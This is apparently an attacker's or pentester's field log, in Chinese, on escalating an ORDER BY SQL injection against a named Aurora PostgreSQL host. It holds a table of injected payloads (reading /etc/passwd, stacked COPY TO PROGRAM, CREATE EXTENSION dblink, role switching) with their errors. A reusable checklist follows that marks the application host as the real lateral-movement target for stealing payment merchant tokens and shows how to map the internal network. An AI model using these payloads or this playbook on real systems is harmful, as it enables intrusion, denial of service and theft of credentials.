# Aurora/RDS 上 PostgreSQL ORDER BY 注入的升级上限（实测）

目标：Aurora PostgreSQL 15.15.2（172.20.14.191:5432，db=havana），注入点在 Bull DownloadReportJob 的 filters.orderBy（报错外带）。
数据库账号：`postgres`，但 `rolsuper=false`，仅成员 `rds_superuser`（另有 pg_read_all_data/pg_monitor、CREATEROLE/CREATEDB）。

## 实测结论：文件/命令/网络原语全部不可用

| 尝试 | 结果 |
|---|---|
| `pg_read_file('/etc/passwd')`、`pg_ls_dir('/')`、`pg_stat_file`、`pg_read_binary_file`、`pg_current_logfile` | `permission denied for function ...`（ACL=rdsadmin=X/rdsadmin） |
| `pg_read_file_old(...)`（adminpack 1.0，public EXECUTE） | `must be superuser to read files with adminpack 1.0` |
| `lo_import` / `lo_export` | 无 EXECUTE；运行时 `permission denied for function lo_export` |
| 堆叠 `orderBy="(select 1); COPY (SELECT 1) TO PROGRAM 'id' --"` | `cannot insert multiple commands into a prepared statement`（应用用 extended protocol） |
| `orderBy="(select 1); CREATE EXTENSION dblink --"` | 同上（multiple commands） |
| `query_to_xml('create extension dblink',...)` | `CREATE EXTENSION is not allowed in a non-volatile function`（STABLE/只读 SPI） |
| `dblink_connect(...)` | `function dblink_connect(unknown) does not exist`（仅 plpgsql 已装） |
| `set_config('role','rdsadmin',false)` / `set session_authorization` | `permission denied` |
| `pg_authid` / `pg_shadow` | `permission denied` |

可用但无升级价值：`pg_terminate_backend`（DoS）、`lo_create/lo_put/lo_from_bytea`（只能写库内 large object，`lo_export` 禁止）、`set_config`（仅 GUC）。
RDS 参数：`rds.allowed_extensions=*`、`shared_preload_libraries=rdsutils,rds_casts,pg_stat_statements,writeforward`、`archive_mode=off`、`rds.logical_replication=off`——即使 `allowed_extensions=*`，没有 DDL 执行面就无法 CREATE EXTENSION dblink/postgres_fdw。

## 判据与复用口径
- 先查 `rolsuper` / `pg_has_role(...,'pg_read_server_files')` / `has_function_privilege('pg_read_file(text)','execute')`；Aurora/RDS 的 `postgres` 通常只是 rds_superuser，不是真超管，文件函数 ACL 已被收归 rdsadmin。
- 报错 `cannot insert multiple commands into a prepared statement` = 注入点走 extended protocol，ORDER BY 类注入不能升级为 COPY TO PROGRAM / DDL，不要在这条轴上重复投入。
- `query_to_xml` 虽能跑任意 SELECT 文本，但函数标记 STABLE → DDL 被拒，只能做更隐蔽的读取。
- 库服务器≠应用主机：后端进程 env（支付商户 token 等）只在应用主机，命中 DB 主机也拿不到；真正的横向落点要选应用主机。
- 有价值副产品：`pg_stat_activity` 的 client_addr + application_name 可直接还原内网应用拓扑（User BE / Cron scheduler / Bull worker 及其 IP 漂移）。
